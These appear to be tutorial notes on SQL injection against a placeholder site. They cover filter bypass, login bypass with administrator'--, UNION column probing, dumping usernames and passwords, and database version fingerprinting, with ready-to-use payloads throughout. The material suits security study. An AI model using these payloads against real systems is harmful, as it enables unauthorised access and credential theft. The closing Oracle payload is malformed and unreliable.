# SQL Injections

You can check whether backend is vulnerable to sql injection via sending symbol **'** as a query

If you receive *Internal Server Error* try to inject

## Retrieving hidden data

Having website

https://insecure-website.com/products?category=Gifts

We have a normal query

> *SELECT * FROM products WHERE category = 'Gifts' AND released = 1*

> *SELECT * FROM products WHERE category = 'PASTE YOUR CODE HERE' AND released = 1*

We want to access to restricted data i.e with no specification for "released" with commenting section starting with **'** 

https://insecure-website.com/products?category=Gifts'--

*--* is a comment indicator and ignores all the other instructions sent in the query

> *SELECT * FROM products WHERE category = 'Gifts'--' AND released = 1*


Another way is to use +OR+1=1-- which is just *TRUE*. We do that with closing the string of your
data input with **'** symbol

https://insecure-website.com/products?category=Gifts'+OR+1=1--

You can insert **'+OR+1=1--** right after **=** in the URL

The following query is

> *SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1*

**Beware of using 1=1 with DELETE or UPDATE queries due to accident data loss**

## Subverting application logic

Imagine we have a form of login which is checked via following sql query:

> *SELECT * FROM users WHERE username = 'wiener' AND password = 'bluecheese'*

Instead of the word "wiener" can be inserted **administrator'--** which leads the server to ignore 
password validation. Same works with **any' or 1=1 --**

> *SELECT * FROM users WHERE username = 'administrator'--' AND password = ''*

## SQL injection UNION attacks

The keyword **UNION** enables you to execute many **SELECT** queries and append result to original query

SELECT a, b FROM table1 UNION SELECT c, d FROM table2

This SQL query returns a single result set with two columns, containing values from columns **a** and **b** in **table1** and columns **c** and **d** in **table2**.

For a UNION query to work, two key requirements must be met:

1. The individual queries must return the same number of columns.
2. The data types in each column must be compatible between the individual queries.

To carry out a SQL injection UNION attack, make sure that your attack meets these two requirements. This normally involves finding out:

1. How many columns are being returned from the original query.
2. Which columns returned from the original query are of a suitable data type to hold the results from the injected query.

### Determining the number of columns required

To determine how many columns there are being returned from the original query there are two methods:

- Iterating over **ORDER BY**

    > *' ORDER BY 1--*
    > *' ORDER BY 2--*
    > *' ORDER BY 3--*
    > etc

When the specified column index exceeds the number of actual columns in the result set, the database returns an error, such as:

> The ORDER BY position number 3 is out of range of the number of items in the select list.

The application might actually return the database error in its HTTP response, but it may also issue a generic error response. In other cases, it may simply return no results at all. Either way, as long as you can detect some difference in the response, you can infer how many columns are being returned from the query.

- Submitting over a series of **UNION SELECT** payloads specifying a different number of null values:

    > *' UNION SELECT NULL--*
    > *' UNION SELECT NULL,NULL--*
    > *' UNION SELECT NULL,NULL,NULL--*
    > etc.

If the number of nulls does not match the number of columns, the database returns an error, such as:

> All queries combined using a UNION, INTERSECT or EXCEPT operator must have an equal number of expressions in their target lists.

NULL is convertible to every common data type, so it maximizes the chance that the payload will succeed when the column count is correct.

As with the **ORDER BY** technique, the application might actually return the database error in its HTTP response, but may return a generic error or simply return no results. When the number of nulls matches the number of columns, the database returns an additional row in the result set, containing null values in each column. The effect on the HTTP response depends on the application's code. If you are lucky, you will see some additional content within the response, such as an extra row on an HTML table. Otherwise, the null values might trigger a different error, such as a NullPointerException. In the worst case, the response might look the same as a response caused by an incorrect number of nulls. This would make this method ineffective.

### Retrieving data from other database tables

With the help of word **UNION** you can retrieve more than allowed from database. Having this form of queries executed in app:

> *SELECT name, description FROM products WHERE category = 'Gifts'*

It can be modified to:

> *' UNION SELECT username, password FROM users--*

which will return all usernames and passwords from users.

### Examining the database in SQL injection attacks

To exploit SQL injection vulnerabilities, it's often necessary to find information about the database. This includes:

1. The type and version of DB
2. The tables and columns the DB contains

### Querying the database type and version

With a **UNION** attack type you can find oud DB version:

> *' UNION SELECT @@version--*


| Database type |	Query |
| :--------: | :-------: |
| Microsoft, MySQL |	SELECT @@version |
| Oracle | SELECT * FROM v$version |
| PostgreSQL | SELECT version() |

So the output might look like:

 Microsoft SQL Server 2016 (SP2) (KB4052908) - 13.0.5026.0 (X64)
Mar 18 2018 09:11:49
Copyright (c) Microsoft Corporation
Standard Edition (64-bit) on Windows Server 2016 Standard 10.0 <X64> (Build 14393: ) (Hypervisor) 

For Oracle DB every **SELECT** must specify a table to select from have its **FROM** so if you don't know the name of the table,
you can used built-in one called **dual**

> *' UNION SELECT v$version-- FROM dual* 